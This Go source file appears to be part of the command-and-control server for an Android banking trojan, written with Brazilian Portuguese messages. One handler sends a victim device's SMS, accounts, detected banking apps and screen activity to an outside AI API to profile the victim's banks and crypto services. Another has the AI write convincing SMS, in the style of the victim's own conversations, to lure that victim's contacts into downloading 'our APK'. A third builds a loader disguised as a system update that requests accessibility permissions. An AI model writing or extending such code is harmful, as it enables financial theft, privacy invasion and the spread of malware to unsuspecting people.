package main

import (
	"bytes"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"time"
)

type AiAnalyzeReq struct {
	Uid      string      `json:"uid"`
	Contacts interface{} `json:"contacts"`
	Calls    interface{} `json:"calls"`
	Location interface{} `json:"location"`
}

func handleAiAnalyze(hub *Hub, smsArch *SmsArchive, store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "método não permitido"})
			return
		}

		var req AiAnalyzeReq
		limitBody(w, r, 1<<20)
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}

		uid := sanitizeUid(req.Uid)
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}

		hub.mu.Lock()
		dev, ok := hub.devices[uid]
		if !ok {
			hub.mu.Unlock()
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "dispositivo não encontrado"})
			return
		}

		u := userFromCtx(r)

		// A cached analysis is served regardless of the 12 h window; only a
		// fresh provider call is rate-limited (and owners always bypass it).
		if dev.AiAnalysis != "" {
			analysis := dev.AiAnalysis
			hub.mu.Unlock()
			writeJSON(w, http.StatusOK, map[string]interface{}{
				"ok":     true,
				"result": map[string]interface{}{"response": analysis},
				"prompt": "Cached",
			})
			return
		}

		if u != nil && u.Role != RoleOwner {
			if time.Now().Unix()-dev.AiLastAnalyzeAt < 12*3600 {
				hub.mu.Unlock()
				writeJSON(w, http.StatusTooManyRequests, map[string]string{"error": "A análise fica disponível apenas uma vez a cada 12 horas."})
				return
			}
		}

		// Gather device context
		devName := dev.Name
		androidVer := dev.AndroidVer
		battery := dev.Battery
		number := dev.Number
		net := dev.Net
		screenOn := dev.ScreenOn
		screenStats := dev.ScreenStats

		apps := make([]string, len(dev.Apps))
		copy(apps, dev.Apps)

		accounts := make([]string, len(dev.Accounts))
		for i, a := range dev.Accounts {
			accounts[i] = a.Name + " (" + a.Type + ")"
		}

		banks := make([]string, len(dev.Banks))
		copy(banks, dev.Banks)

		hub.mu.Unlock()

		// Gather sms (take top 100 to have more data for services)
		smsList := smsArch.Load(uid)

		// Build a prompt summarizing the device state
		prompt := fmt.Sprintf("Análise do dispositivo:\nModelo: %s\nAndroid: %d\nBateria: %d%%\nTelefone: %s\nRede: %s\n", devName, androidVer, battery, number, net)
		prompt += fmt.Sprintf("Estado da tela: %s\n", func() string {
			if screenOn {
				return "LIGADA (o usuário está ativo agora)"
			}
			return "DESLIGADA (dispositivo em repouso)"
		}())
		if screenStats.OnCount > 0 || screenStats.TotalOnTimeSec > 0 {
			prompt += fmt.Sprintf("Ativações da tela: %d, Tempo total de tela: %d min\n", screenStats.OnCount, screenStats.TotalOnTimeSec/60)
			if len(screenStats.RecentSessions) > 0 {
				prompt += "Últimas sessões de tela:\n"
				for i, s := range screenStats.RecentSessions {
					if i >= 6 {
						break
					}
					prompt += fmt.Sprintf(" - %s até %s (%d s)\n", time.Unix(s.OnAt, 0).Format("15:04"), time.Unix(s.OffAt, 0).Format("15:04"), s.DurationSec)
				}
			}
		}
		prompt += "\n"

		if len(accounts) > 0 {
			prompt += "Contas no dispositivo:\n"
			for _, acc := range accounts {
				prompt += "- " + acc + "\n"
			}
			prompt += "\n"
		}

		if len(banks) > 0 {
			prompt += "Aplicativos bancários instalados (detecção):\n"
			for _, bank := range banks {
				prompt += "- " + bank + "\n"
			}
			prompt += "\n"
		}

		prompt += "Aplicativos (Top 50):\n"
		for i, app := range apps {
			if i >= 50 {
				break
			}
			prompt += fmt.Sprintf("- %s\n", app)
		}

		prompt += "\nSMS (100 mais recentes):\n"
		for i, sms := range smsList {
			if i >= 100 {
				break
			}
			prompt += fmt.Sprintf("De: %s\nTexto: %s\n\n", sms.From, sms.Text)
		}

		prompt += "\nAnalise estes dados e produza um resumo curto. Obrigatoriamente indique quais serviços o usuário utiliza (bancos, lojas, redes sociais, cripto etc.), com base nos textos e remetentes dos SMS. Responda em português do Brasil."

		cfg := store.Get()
		apiKey := cfg.AiKey
		if apiKey == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "chave de API do NeAI não configurada (AiKey)"})
			return
		}

		// Call NeAI web API
		neaiUrl := "https://neaiweb.com/api/chat"
		payload := map[string]interface{}{
			"key":           apiKey,
			"message":       prompt,
			"session_id":    fmt.Sprintf("analyzer-%s-%d", uid, time.Now().Unix()),
			"session_title": "Análise do dispositivo " + devName,
			"history":       []interface{}{},
			"reasoning":     true,
			"web_search":    false,
		}

		payloadBytes, err := json.Marshal(payload)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "falha ao codificar o payload do NeAI"})
			return
		}

		apiReq, err := http.NewRequest(http.MethodPost, neaiUrl, bytes.NewBuffer(payloadBytes))
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "falha ao criar a requisição do NeAI"})
			return
		}
		apiReq.Header.Set("Content-Type", "application/json")
		apiReq.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36")

		client := &http.Client{Timeout: 60 * time.Second}
		resp, err := client.Do(apiReq)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "erro da API do NeAI: " + err.Error()})
			return
		}
		bodyBytes, _ := io.ReadAll(resp.Body)
		defer resp.Body.Close()

		var neaiResp map[string]interface{}
		if err := json.Unmarshal(bodyBytes, &neaiResp); err != nil {
			// Instead of just saying "invalid format", output the raw text
			writeJSON(w, http.StatusInternalServerError, map[string]string{
				"error": "formato de resposta inválido do NeAI: " + string(bodyBytes),
			})
			return
		}

		// Extract text to cache
		var responseText string
		if respText, ok := neaiResp["reply"].(string); ok {
			responseText = respText
		} else if respText, ok := neaiResp["response"].(string); ok { // Fallback just in case
			responseText = respText
		} else if detailText, ok := neaiResp["detail"].(string); ok {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "Erro da API: " + detailText})
			return
		} else {
			respBytes, _ := json.MarshalIndent(neaiResp, "", "  ")
			responseText = string(respBytes)
		}

		// Save back to device
		hub.mu.Lock()
		if dev, ok := hub.devices[uid]; ok {
			dev.AiAnalysis = responseText
			dev.AiLastAnalyzeAt = time.Now().Unix()
			hub.saveDevicesLocked()
		}
		hub.mu.Unlock()

		// Return success
		writeJSON(w, http.StatusOK, map[string]interface{}{
			"ok":     true,
			"result": map[string]interface{}{"response": responseText},
			"prompt": prompt,
		})
	}
}

// ── Traffic AI suggest ─────────────────────────────────────────────────────

type AiTrafficReq struct {
	Name string `json:"name"`
	Msgs []struct {
		Dir  string `json:"dir"`
		Body string `json:"body"`
	} `json:"msgs"`
}

func handleAiTrafficSuggest(store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "método não permitido"})
			return
		}
		var req AiTrafficReq
		limitBody(w, r, 1<<20)
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}

		cfg := store.Get()
		apiKey := cfg.AiKey
		if apiKey == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "chave de API do NeAI não configurada (AiKey)"})
			return
		}

		prompt := fmt.Sprintf("Contato salvo no telefone como: \"%s\"\n\nConversa completa (in = recebida, out = enviada):\n", req.Name)
		for _, m := range req.Msgs {
			dir := "Recebida"
			if m.Dir == "out" {
				dir = "Enviada"
			}
			prompt += fmt.Sprintf("[%s]: %s\n", dir, m.Body)
		}
		prompt += "\nTarefa: crie 3 SMS convincentes para enviar a esta pessoa. Baseie-se no estilo de conversa, no assunto e no tipo de relação. As mensagens devem soar naturais. Numere-as. A ideia é que a pessoa baixe nosso APK pelo link. Responda em português do Brasil."

		payload := map[string]interface{}{
			"key":           apiKey,
			"message":       prompt,
			"session_id":    fmt.Sprintf("traffic-%d", time.Now().UnixNano()),
			"session_title": "Tráfego: " + req.Name,
			"history":       []interface{}{},
			"reasoning":     false,
			"web_search":    false,
		}

		payloadBytes, _ := json.Marshal(payload)
		apiReq, err := http.NewRequest(http.MethodPost, "https://neaiweb.com/api/chat", bytes.NewBuffer(payloadBytes))
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "erro ao montar a requisição"})
			return
		}
		apiReq.Header.Set("Content-Type", "application/json")
		apiReq.Header.Set("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/115.0.0.0 Safari/537.36")

		client := &http.Client{Timeout: 60 * time.Second}
		resp, err := client.Do(apiReq)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "erro da API do NeAI: " + err.Error()})
			return
		}
		bodyBytes, _ := io.ReadAll(resp.Body)
		resp.Body.Close()

		var neaiResp map[string]interface{}
		if err := json.Unmarshal(bodyBytes, &neaiResp); err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "resposta inválida: " + string(bodyBytes)})
			return
		}

		var text string
		if t, ok := neaiResp["reply"].(string); ok {
			text = t
		} else if t, ok := neaiResp["response"].(string); ok {
			text = t
		} else if d, ok := neaiResp["detail"].(string); ok {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": d})
			return
		} else {
			b, _ := json.MarshalIndent(neaiResp, "", "  ")
			text = string(b)
		}

		writeJSON(w, http.StatusOK, map[string]interface{}{"ok": true, "text": text})
	}
}

// ── Traffic quick-build: loader for the same worker nick, accessibility auto-request ──

func handleTrafficBuild(hub *Hub, builder *Builder, store *ConfigStore) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		if r.Method != http.MethodPost {
			writeJSON(w, http.StatusMethodNotAllowed, map[string]string{"error": "método não permitido"})
			return
		}
		var req struct {
			Uid        string `json:"uid"`
			CampaignID string `json:"campaign_id"`
		}
		limitBody(w, r, 1<<20)
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}
		uid := sanitizeUid(req.Uid)
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		hub.mu.Lock()
		dev, ok := hub.devices[uid]
		var workerNick string
		if ok {
			workerNick = dev.WorkerNick
		}
		hub.mu.Unlock()
		if !ok {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "dispositivo não encontrado"})
			return
		}

		// Traffic quick-build uses the requested campaign or the newest one.
		var campaign *Campaign
		if req.CampaignID != "" {
			campaign = builder.campaigns.Get(req.CampaignID)
		}
		if campaign == nil {
			if list := builder.campaigns.List(); len(list) > 0 {
				campaign = &list[0]
			}
		}
		if campaign == nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "nenhuma campanha cadastrada"})
			return
		}
		versionCode, err := builder.campaigns.AllocateVersionCode(campaign.ID)
		if err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": err.Error()})
			return
		}
		job := builder.Submit(
			"Atualização do sistema",
			workerNick,
			"", "", 0,
			"", "", "pt", 0,
			Perms{Access: true, Notif: true},
			campaign,
			versionCode,
			"",
		)
		cfg := store.Get()
		downloadURL := cfg.PublicURL + "/download/" + job.ID + "/loader.apk"
		writeJSON(w, http.StatusOK, map[string]string{
			"job_id":       job.ID,
			"download_url": downloadURL,
		})
	}
}
